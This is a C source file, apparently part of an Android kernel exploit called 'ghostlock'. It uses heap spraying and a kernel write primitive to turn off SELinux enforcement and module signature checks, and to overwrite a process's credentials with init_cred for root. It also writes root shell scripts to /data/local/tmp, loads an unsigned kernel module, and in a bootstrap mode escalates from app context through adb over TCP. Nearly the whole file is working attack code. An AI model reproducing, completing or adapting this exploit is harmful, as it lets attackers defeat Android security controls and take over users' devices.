static int do_one_write(uintptr_t target, const char *desc, int mode) {
  pr_info("=== %s === target=0x%016zx mode=%d\n", desc, target, mode);
  pselect_child_node = 1;
  set_pselect_write_mode(target, 0, mode);
  TIMER("  heap spray start");
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
  if (!page_base) { pr_warning("  heap spray failed\n"); clear_pselect_write(); return 0; }
  TIMER("  heap spray done");

  uint64_t pc, right;
  if (mode == 1) {
    /* *(selinux_state) = init_stack (low byte 0 -> enforcing=0). */
    right = text_addr(target) & ~(uintptr_t)7;
    pc = text_addr(KIMAGE_TEXT_BASE + STAGE_INIT_STACK_OFF);
  } else if (mode == 2) {
    /* *(child->cred) = init_cred. */
    pc = text_addr(g_init_cred_image);
    right = target;
  } else if (mode == 4) {
    pc = fake_fops;
    right = text_addr(target);
  } else {
    right = text_addr(target);
    pc = text_addr(KIMAGE_TEXT_BASE + STAGE_INIT_STACK_OFF);
  }
  int ok = (run_stack_stage(pc, right) == 0);
  TIMER("  PI stack stage done");
  clear_pselect_write();
  return ok;
}

static int check_selinux_off(void) {
  int efd = open("/sys/fs/selinux/enforce", O_RDONLY);
  if (efd < 0) return 1;
  char b[4] = {0};
  read(efd, b, sizeof(b));
  close(efd);
  return b[0] == '0';
}

static void slab_drain(void);

/* 0 = enforced, 1 = off/absent, -1 = unreadable */
static int check_sig_enforce_off(void) {
  int fd = open("/sys/module/module/parameters/sig_enforce", O_RDONLY);
  if (fd < 0) return errno == ENOENT ? 1 : -1;
  char b[8] = {0};
  read(fd, b, sizeof(b) - 1);
  close(fd);
  return b[0] == 'N' || b[0] == '0';
}

static void disable_sig_enforce(void) {
  if (!active_offsets || !active_offsets->off_sig_enforce) return;
  int st = check_sig_enforce_off();
  if (st == 1) { pr_success("sig_enforce already off\n"); return; }
  for (int att = 1; att <= 5; att++) {
    slab_drain();
    pr_info("W1b attempt %d/5: sig_enforce\n", att);
    do_one_write(KIMAGE_TEXT_BASE + SIG_ENFORCE_OFF, "W1b: sig_enforce", 1);
    usleep(100000);
    st = check_sig_enforce_off();
    if (st == 1) { pr_success("sig_enforce DISABLED (unsigned modules allowed)\n"); return; }
  }
  pr_warning("W1b: sig_enforce not verified off\n");
}

static void fix_selinux_policy(void) {
  static const char fix_script[] =
    "#!/system/bin/sh\n"
    "P=/sys/fs/selinux/policy\n"
    "L=/sys/fs/selinux/load\n"
    "T=/data/local/tmp/.ghostlock_policy.bin\n"
    "cp $P $T 2>/dev/null || exit 1\n"
    "SZ=$(wc -c < $T)\n"
    "[ \"$SZ\" -gt 20 ] || exit 1\n"
    "ID_LEN=$(dd if=$T bs=1 skip=4 count=4 2>/dev/null | od -A n -t u4 | tr -d ' ')\n"
    "CO=$((4 + 4 + ID_LEN + 4))\n"
    "CFG=$(dd if=$T bs=1 skip=$CO count=4 2>/dev/null | od -A n -t u4 | tr -d ' ')\n"
    "NEW=$(( CFG | 0xC0000000 ))\n"
    "if [ \"$NEW\" != \"$CFG\" ]; then\n"
    "  printf '\\\\x%02x\\\\x%02x\\\\x%02x\\\\x%02x' "
      "$((NEW & 0xFF)) $(((NEW>>8) & 0xFF)) $(((NEW>>16) & 0xFF)) $(((NEW>>24) & 0xFF))"
      " | dd of=$T bs=1 seek=$CO conv=notrunc 2>/dev/null\n"
    "fi\n"
    "cat $T > $L 2>/dev/null\n"
    "rm -f $T\n";
  int sfd = open("/data/local/tmp/.ghostlock_fixpol.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);
  if (sfd < 0) { pr_info("fix_policy: write script failed errno=%d\n", errno); return; }
  write(sfd, fix_script, strlen(fix_script));
  close(sfd);
  int ret = system("su -c 'sh /data/local/tmp/.ghostlock_fixpol.sh' 2>/dev/null");
  unlink("/data/local/tmp/.ghostlock_fixpol.sh");
  pr_info("fix_policy: script exit=%d\n", ret);
}

static void slab_drain(void) {
  struct timespec up;
  clock_gettime(CLOCK_BOOTTIME, &up);
  int waves = (up.tv_sec > 60) ? 5 : 2;
  int batch = (up.tv_sec > 60) ? 400 : 200;
  for (int wave = 0; wave < waves; wave++) {
    pid_t *drain = calloc(batch, sizeof(pid_t));
    int n = 0;
    for (int i = 0; i < batch; i++) {
      drain[i] = fork();
      if (drain[i] == 0) { pause(); _exit(0); }
      if (drain[i] > 0) n++;
    }
    for (int i = 0; i < n; i++) {
      kill(drain[i], SIGKILL);
      waitpid(drain[i], NULL, 0);
    }
    free(drain);
    sched_yield();
  }
}

static void write_root_script(void) {
  int sfd = open("/data/local/tmp/.ghostlock_root.sh", O_WRONLY|O_CREAT|O_TRUNC, 0755);
  if (sfd < 0) return;
  const char *script =
    "#!/system/bin/sh\n"
    "echo '[+] root shell pid='$$ 'uid='$(id -u)\n"
    "echo '[*] ctx='$(cat /proc/self/attr/current 2>/dev/null)\n"
    "grep -E '^(Uid|Gid|CapEff):' /proc/self/status 2>/dev/null\n"
    "id\n"
    "echo 0 > /sys/fs/selinux/enforce; echo '[*] syswrite='$?\n"
    "setprop debug.ghostlock 1 2>/dev/null; echo '[*] setprop='$?\n"
    "echo '[*] enforce='$(cat /sys/fs/selinux/enforce 2>/dev/null)\n"
    "echo '[*] sig_enforce='$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)\n"
    "if [ -t 0 ]; then exec /system/bin/sh -i; fi\n";
  write(sfd, script, strlen(script));
  close(sfd);
}

/* perf_find_task - only used when perf is available (shell context) */
static uintptr_t perf_find_task(void) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 5000;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = (1ULL << 32) - 1;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.exclude_idle = 1;

  errno = 0;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
  if (fd < 0) { pr_error("perf_event_open failed errno=%d\n", errno); return 0; }
  size_t msz = 4096 * (1 + 32);
  void *buf = mmap(NULL, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (buf == MAP_FAILED) { pr_error("perf mmap failed errno=%d\n", errno); close(fd); return 0; }
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (volatile int i = 0; i < 500000; i++) syscall(__NR_getpid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  struct perf_event_mmap_page *hdr = buf;
  uint64_t head = hdr->data_head;
  __sync_synchronize();
  char *base = (char *)buf + 4096;
  size_t dsz = 4096 * 32;
  uint64_t pos = hdr->data_tail;
  uintptr_t cands[256]; int nc = 0;
  while (pos < head && nc < 256) {
    struct perf_event_header *ev = (void *)(base + (pos % dsz));
    if (ev->size == 0) break;
    if (ev->type == PERF_RECORD_SAMPLE) {
      char *p = (char *)ev + sizeof(*ev);
      p += 8; /* skip IP */
      uint64_t abi = *(uint64_t *)p; p += 8;
      if (abi == 1 || abi == 2) {
        uint64_t *regs = (uint64_t *)p;
        for (int i = 0; i < 32 && nc < 256; i++) {
          uint64_t v = regs[i];
          if (v > 0xffffff8000000000ULL && v < 0xfffffffe00000000ULL)
            cands[nc++] = v;
        }
      }
    }
    pos += ev->size;
  }
  hdr->data_tail = head; munmap(buf, msz); close(fd);
  if (!nc) return 0;
  uintptr_t best = 0; int best_cnt = 0;
  for (int i = 0; i < nc; i++) {
    int cnt = 0;
    for (int j = 0; j < nc; j++) if (cands[j] == cands[i]) cnt++;
    if (cnt > best_cnt) { best_cnt = cnt; best = cands[i]; }
  }
  pr_info("perf task: 0x%016zx (%d/%d votes)\n", best, best_cnt, nc);
  return best;
}

struct child_shared {
  volatile int ready;        /* child is in pure userspace spin loop */
  volatile unsigned long spin; /* proves child returned to userspace */
  volatile int cmd;          /* parent: 1 = run getuid check */
  volatile int ack;          /* child: incremented after getuid returns */
  volatile unsigned int uid;
  volatile uint64_t kln;     /* runtime kallsyms_lookup_name for SukiSU late-load */
};

struct child_pipes {
  int task_r, task_w, cmd_r, cmd_w, uid_r, uid_w;
  struct child_shared *sh;
};

static char *read_whole_file(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return NULL;
  struct stat st;
  if (fstat(fd, &st) < 0 || st.st_size <= 0 || st.st_size > (32 << 20)) {
    close(fd);
    errno = EINVAL;
    return NULL;
  }
  size_t len = (size_t)st.st_size;
  char *buf = malloc(len);
  if (!buf) {
    close(fd);
    errno = ENOMEM;
    return NULL;
  }
  size_t got = 0;
  while (got < len) {
    ssize_t n = read(fd, buf + got, len - got);
    if (n < 0) {
      if (errno == EINTR) continue;
      int e = errno;
      free(buf);
      close(fd);
      errno = e;
      return NULL;
    }
    if (n == 0) break;
    got += (size_t)n;
  }
  close(fd);
  if (got != len) {
    free(buf);
    errno = EIO;
    return NULL;
  }
  *out_len = len;
  return buf;
}

static int run_sukisu_flow(uint64_t kln) {
  char ctx[128], enforce[32], sig[32];
  read_first_line("/proc/self/attr/current", ctx, sizeof(ctx));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  read_first_line("/sys/module/module/parameters/sig_enforce", sig, sizeof(sig));
  pr_info("[sukisu] pre-load uid=%d ctx=%s enforce=%s sig_enforce=%s kln=0x%llx\n",
          getuid(), ctx, enforce, sig, (unsigned long long)kln);
  if (!g_sukisu_ko_path || !g_sukisu_ko_path[0] ||
      !g_sukisu_setup_path || !g_sukisu_setup_path[0]) {
    pr_error("[sukisu] usage: ghostlock sukisu <module.ko> <setup.sh>\n");
    return 1;
  }
  size_t ko_len = 0;
  char *ko = read_whole_file(g_sukisu_ko_path, &ko_len);
  if (!ko) {
    pr_error("[sukisu] cannot read %s errno=%d\n", g_sukisu_ko_path, errno);
    return 1;
  }
  char params[96];
  snprintf(params, sizeof(params), "kln=0x%llx level=3", (unsigned long long)kln);
  errno = 0;
  long ir = syscall(__NR_init_module, ko, (unsigned long)ko_len, params);
  int ie = errno;
  free(ko);
  pr_info("[sukisu] init_module(%zu bytes) ret=%ld errno=%d\n", ko_len, ir, ir ? ie : 0);
  if (ir != 0 && ie == EEXIST) {
    /* Already loaded in this boot: skip the reload and re-run setup so a
     * failed manager crown can be retried without rebooting. */
    pr_info("[sukisu] module already loaded; reusing it\n");
  } else if (ir != 0) {
    pr_error("[sukisu] module load failed: %s\n", strerror(ie));
    return 1;
  }
  read_first_line("/proc/self/attr/current", ctx, sizeof(ctx));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  pr_success("[sukisu] module loaded ctx=%s enforce=%s\n", ctx, enforce);
  pid_t sp = fork();
  if (sp == 0) {
    execl("/system/bin/sh", "sh", g_sukisu_setup_path, NULL);
    _exit(127);
  }
  if (sp < 0) {
    pr_error("[sukisu] fork setup failed errno=%d\n", errno);
    return 1;
  }
  int st = 0;
  waitpid(sp, &st, 0);
  int rc = WIFEXITED(st) ? WEXITSTATUS(st) : 128;
  pr_info("[sukisu] setup exit=%d\n", rc);
  return rc == 0 ? 0 : 1;
}

static void child_main(struct child_pipes *p) {
  close(p->task_r); close(p->cmd_w); close(p->uid_r);
  uintptr_t my_task = perf_find_task();
  write(p->task_w, &my_task, sizeof(my_task));
  close(p->task_w);
  if (!my_task) _exit(1);

  struct child_shared *sh = p->sh;
  unsigned long n = 0;
  __sync_synchronize();
  sh->ready = 1;
  __sync_synchronize();

  /* No syscalls here: parent swaps task->cred while we are in userspace, so
   * oplus_invoke_syscall cannot observe the change at a syscall exit. */
  for (;;) {
    for (int i = 0; i < 256; i++) {
      n++;
      __asm__ volatile("yield" ::: "memory");
    }
    sh->spin = n;
    if (sh->cmd == 1) {
      sh->cmd = 0;
      break;
    }
  }

  uint32_t u;
  for (;;) {
    __sync_synchronize();
    u = (uint32_t)syscall(SYS_getuid);
    sh->uid = u;
    __sync_synchronize();
    sh->ack++;
    __sync_synchronize();
    if (u == 0) break;
    /* Not root yet: return to pure userspace spin for another W2 round. */
    for (;;) {
      for (int i = 0; i < 256; i++) {
        n++;
        __asm__ volatile("yield" ::: "memory");
      }
      sh->spin = n;
      if (sh->cmd == 1) {
        sh->cmd = 0;
        break;
      }
    }
  }

  close(p->cmd_r); close(p->uid_w);

  pid_t gc = fork();
  if (gc == 0) {
    /* The forked child gets cred == real_cred (copy_creds), so commit_creds
     * inside setresuid/setcon is legal here.  Doing this in the W2 child
     * itself trips BUG_ON(task->cred != task->real_cred). */
    syscall(SYS_setresgid, 0, 0, 0);
    syscall(SYS_setresuid, 0, 0, 0);

    /* init_cred carries the kernel SID.  Property service, servicemanager and
     * init ctl all refuse callers from that domain, so move to a userspace
     * domain before exec'ing the shell.  SELinux is permissive here. */
    static const char *ctxs[] = {
      "u:r:shell:s0", "u:r:su:s0", "u:r:init:s0",
      "u:r:system_server:s0", "u:r:magisk:s0", "u:r:ksu:s0"
    };
    int got_ctx = 0;
    for (size_t i = 0; i < sizeof(ctxs) / sizeof(ctxs[0]); i++) {
      int cf = open("/proc/self/attr/current", O_WRONLY);
      if (cf < 0) break;
      ssize_t w = write(cf, ctxs[i], strlen(ctxs[i]));
      int we = errno;
      close(cf);
      char now[128] = "?";
      read_first_line("/proc/self/attr/current", now, sizeof(now));
      pr_info("[ctx] current %s write=%zd errno=%d now=%s\n",
              ctxs[i], w, w < 0 ? we : 0, now);
      if (w == (ssize_t)strlen(ctxs[i]) && !strstr(now, "kernel")) {
        got_ctx = 1;
        break;
      }
    }
    if (!got_ctx) {
      /* Unknown-context fallback: setprocattr("exec") may force a SID and let
       * the following execve carry it. */
      int ef = open("/proc/self/attr/exec", O_WRONLY);
      if (ef >= 0) {
        ssize_t w = write(ef, "u:r:shell:s0", 12);
        pr_info("[ctx] exec u:r:shell:s0 write=%zd errno=%d\n", w, w < 0 ? errno : 0);
        close(ef);
      } else {
        pr_warning("[ctx] open attr/exec failed errno=%d\n", errno);
      }
    }

    int efd = open("/sys/fs/selinux/enforce", O_WRONLY);
    if (efd >= 0) { write(efd, "0", 1); close(efd); }
    if (g_sukisu_mode) {
      int rc = run_sukisu_flow(sh->kln);
      _exit(rc ? 1 : 0);
    }
    execl("/system/bin/sh", "sh", "/data/local/tmp/.ghostlock_root.sh", NULL);
    _exit(1);
  }
  if (gc > 0) waitpid(gc, NULL, 0);
  _exit(0);
}

static pid_t spawn_child(struct child_pipes *p) {
  int p1[2], p2[2], p3[2];
  if (pipe(p1) < 0 || pipe(p2) < 0 || pipe(p3) < 0) return -1;
  p->task_r = p1[0]; p->task_w = p1[1];
  p->cmd_r = p2[0]; p->cmd_w = p2[1];
  p->uid_r = p3[0]; p->uid_w = p3[1];
  p->sh = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
               MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (p->sh == MAP_FAILED) { p->sh = NULL; return -1; }
  memset(p->sh, 0, sizeof(*p->sh));
  pid_t child = fork();
  if (child < 0) { munmap(p->sh, 4096); p->sh = NULL; return -1; }
  if (child == 0) { child_main(p); _exit(1); }
  close(p->task_w); close(p->cmd_r); close(p->uid_w);
  return child;
}

int run_exploit(int argc, char **argv) {
  (void)argc; (void)argv;
  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();

  if (!active_offsets && select_offsets() < 0) return 1;

  log_startup_context();
  init_p0_profile();
  init_ashmem_path();
  pin_to_core(CORE);

  kaslr_slide = 0;
  kaslr_base = KIMAGE_TEXT_BASE;
  if (active_offsets->kimage_text_base) {
    kaslr_base = active_offsets->kimage_text_base;
  }
  kaslr_done = 1;

  timer_reset();
  TIMER("exploit start");

  write_root_script();

  /* Phase 1: Disable SELinux (+ optional fops redirect for UMH path) */
  int selinux_ok = check_selinux_off();
  int umh_available = active_offsets &&
      active_offsets->off_system_unbound_wq &&
      active_offsets->off_ashmem_misc_fops;

  if (!selinux_ok && umh_available) {
    /* UMH path: mode=4 redirects miscdevice fops via W0's pi_tree.
     * miscdevice starts at ASHMEM_FOPS_PTR (repr(transparent) Registration).
     * fops at miscdevice+0x10 = ASHMEM_MISC_FOPS. */
    pr_info("UMH path: fops redirect (mode=4)...\n");
    slab_drain();
    TIMER("pre-UMH drain");
    do_one_write(ASHMEM_MISC_FOPS, "fops redirect", 4);
    TIMER("fops redirect done");
    selinux_ok = check_selinux_off();
  }

  if (!selinux_ok && !root_child_done) {
    /* Fallback: direct PI write to selinux_enforcing */
    slab_drain();
    TIMER("pre-W1 drain");
    for (int att = 1; att <= 5 && !selinux_ok; att++) {
      pr_info("Write 1 attempt %d/5\n", att);
      do_one_write(SELINUX_ENFORCING, "W1: SELinux", 1);
      usleep(100000);
      if (check_selinux_off()) { pr_success("SELinux DISABLED\n"); selinux_ok = 1; }
    }
    if (!selinux_ok) { pr_error("Write 1 failed\n"); return 1; }
    TIMER("Write 1 complete");
  } else if (!selinux_ok && root_child_done) {
    selinux_ok = 1;
  } else {
    pr_success("SELinux off (UMH or already)\n");
  }

  disable_sig_enforce();

  /* Phase 2: Check if UMH root succeeded */
  if (root_child_done) {
    pr_success("UMH root done — skipping W2\n");
    TIMER("exploit complete (UMH)");
    pr_info("waiting for su...\n");
    for (int i = 0; i < 60; i++) {
      if (system("su -c 'id' > /dev/null 2>&1") == 0) {
        pr_success("su ready, fixing SELinux policy\n");
        fix_selinux_policy();
        system("su -c 'setenforce 1' > /dev/null 2>&1");
        pr_success("sepolicy fix done\n");
        break;
      }
      sleep(1);
    }
    return 0;
  }

  /* Phase 2 fallback: Find child task_struct + cred overwrite */
  pr_info("UMH not available, falling back to W2 cred path\n");
  slab_drain();
  TIMER("pre-W2 drain");

  struct child_pipes pipes;
  pid_t child = spawn_child(&pipes);
  if (child < 0) { pr_error("fork failed\n"); return 1; }

  uintptr_t child_task = 0;
  read(pipes.task_r, &child_task, sizeof(child_task));
  close(pipes.task_r);
  TIMER("perf_find_task done");

  if (!child_task) {
    pr_info("perf returned 0, retrying...\n");
    close(pipes.cmd_w); close(pipes.uid_r);
    if (pipes.sh) munmap(pipes.sh, 4096);
    waitpid(child, NULL, 0);
    child = spawn_child(&pipes);
    if (child < 0) { pr_error("retry fork failed\n"); return 1; }
    read(pipes.task_r, &child_task, sizeof(child_task));
    close(pipes.task_r);
  }

  if (!child_task) {
    pr_error("Cannot find task_struct (perf blocked by seccomp?)\n");
    close(pipes.cmd_w); close(pipes.uid_r);
    waitpid(child, NULL, 0);
    return 1;
  }

  pr_info("child_pid=%d child_task=0x%016zx\n", child, child_task);
  pselect_child_node = 1;

  struct child_shared *sh = pipes.sh;
  int parked = 0;
  for (int i = 0; i < 5000; i++) {
    if (sh->ready && sh->spin > 0) { parked = 1; break; }
    usleep(1000);
  }
  if (!parked) {
    pr_error("child did not park in userspace spin\n");
    kill(child, SIGKILL);
    waitpid(child, NULL, 0);
    return 1;
  }
  pr_success("child parked in userspace (W2 cred swap is syscall-free)\n");

  if (g_sukisu_mode) {
    if (!active_offsets->off_kallsyms_lookup_name) {
      pr_error("sukisu: missing off_kallsyms_lookup_name for %s\n", active_offsets->uname_r);
      kill(child, SIGKILL);
      waitpid(child, NULL, 0);
      return 1;
    }
    sh->kln = kaslr_base + active_offsets->off_kallsyms_lookup_name;
    pr_info("sukisu: kln=0x%llx (base=0x%llx + 0x%llx)\n",
            (unsigned long long)sh->kln, (unsigned long long)kaslr_base,
            (unsigned long long)active_offsets->off_kallsyms_lookup_name);
  }

  int got_root = 0;
  unsigned long last_spin = sh->spin;
  int last_ack = sh->ack;
  for (int round = 1; round <= 10 && !got_root; round++) {
    int moving = 0;
    for (int i = 0; i < 1000; i++) {
      if (sh->spin != last_spin) { moving = 1; break; }
      usleep(1000);
    }
    if (!moving) pr_warning("round %d: child spin did not advance\n", round);
    last_spin = sh->spin;
    pr_info("round %d/10: cred write\n", round);
    slab_drain();
    do_one_write(child_task + TASK_CRED_OFF, "W2: cred", 2);
    usleep(50000);
    sh->cmd = 1;
    __sync_synchronize();
    int acked = 0;
    for (int i = 0; i < 5000; i++) {
      if (sh->ack != last_ack) { acked = 1; break; }
      usleep(1000);
    }
    if (!acked) { pr_error("round %d: child check timeout\n", round); break; }
    last_ack = sh->ack;
    uint32_t child_uid = sh->uid;
    pr_info("child uid = %u\n", child_uid);
    if (child_uid == 0) { pr_success("child is root!\n"); got_root = 1; }
  }

  close(pipes.cmd_w); close(pipes.uid_r);

  if (!got_root) {
    pr_error("failed after 10 rounds\n");
    kill(child, SIGKILL);
    waitpid(child, NULL, 0);
    return 1;
  }

  TIMER("exploit complete");
  pr_info("waiting for root shell to exit...\n");
  waitpid(child, NULL, 0);
  if (sh) munmap(sh, 4096);

  return 0;
}

int install_embedded_wallpaper(void) { return 0; }

static int run_write1_only(void);
extern int mini_adb_port;
extern int mini_adb_shell(const char *cmd);

/* --bootstrap mode: runs from app context (any UID, with seccomp).
 * 1) Write 1 → SELinux off
 * 2) setprop to enable adb TCP on 5555 (SELinux off → property_service allows it)
 * 3) mini-adb connects to 127.0.0.1:5555, authenticates with pre-pushed key,
 *    runs full exploit via adb shell (no app seccomp → perf works)
 */
static int run_bootstrap(void) {
  log_startup_context();

  int ret = run_write1_only();
  if (ret != 0) return ret;

  /* Wait for adb TCP — read the actual port from system property */
  int adb_port = 5555;
  char port_buf[32] = {};
  read_first_line("/data/local/tmp/a/adb_port", port_buf, sizeof(port_buf));
  if (port_buf[0]) adb_port = atoi(port_buf);
  if (adb_port <= 0 || adb_port > 65535) adb_port = 5555;
  pr_info("Waiting for adb TCP on port %d...\n", adb_port);
  for (int i = 0; i < 30; i++) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in addr = {
      .sin_family = AF_INET,
      .sin_port = htons(adb_port),
      .sin_addr.s_addr = htonl(0x7f000001)
    };
    int c = (sock >= 0) ? connect(sock, (struct sockaddr *)&addr, sizeof(addr)) : -1;
    if (sock >= 0) close(sock);
    if (c == 0) {
      pr_success("adbd ready on port %d (attempt %d)\n", adb_port, i + 1);
      goto tcp_ready;
    }
    usleep(1000000);
  }
  pr_error("adbd not on TCP %d after 30s\n", adb_port);
  return 1;
tcp_ready:
  usleep(200000);
  mini_adb_port = adb_port;
  pr_info("Connecting via mini-adb on port %d...\n", adb_port);
  int adb_ret = mini_adb_shell("/data/local/tmp/a/e");
  pr_info("mini-adb returned %d\n", adb_ret);

  return adb_ret;
}

static int run_write1_only(void) {
  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();
  if (!active_offsets && select_offsets() < 0) return 1;
  init_p0_profile();
  init_ashmem_path();
  pin_to_core(CORE);
  kaslr_slide = 0;
  kaslr_base = KIMAGE_TEXT_BASE;
  if (active_offsets->kimage_text_base) {
    kaslr_base = active_offsets->kimage_text_base;
  }
  kaslr_done = 1;

  if (check_selinux_off()) {
    pr_success("SELinux already off\n");
    return 0;
  }

  for (int att = 1; att <= 20; att++) {
    slab_drain();
    pr_info("Write 1 attempt %d/20\n", att);
    do_one_write(SELINUX_ENFORCING, "W1: SELinux", 1);
    usleep(100000);
    if (check_selinux_off()) {
      pr_success("SELinux DISABLED\n");
      return 0;
    }
  }
  pr_error("Write 1 failed after 20 attempts\n");
  return 1;
}

int main(int argc, char **argv) {
    handle_umh_mode(argc, argv);
    if (argc > 1 && strcmp(argv[1], "--bootstrap") == 0)
        return run_bootstrap();
    if (argc > 1 && strcmp(argv[1], "--write1") == 0)
        return run_write1_only();
    if (argc > 1 && strcmp(argv[1], "sukisu") == 0) {
        if (argc < 4) {
            pr_error("usage: %s sukisu <module.ko> <setup.sh>\n", argv[0]);
            return 1;
        }
        g_sukisu_mode = 1;
        g_sukisu_ko_path = argv[2];
        g_sukisu_setup_path = argv[3];
    }
    return run_exploit(argc, argv);
}
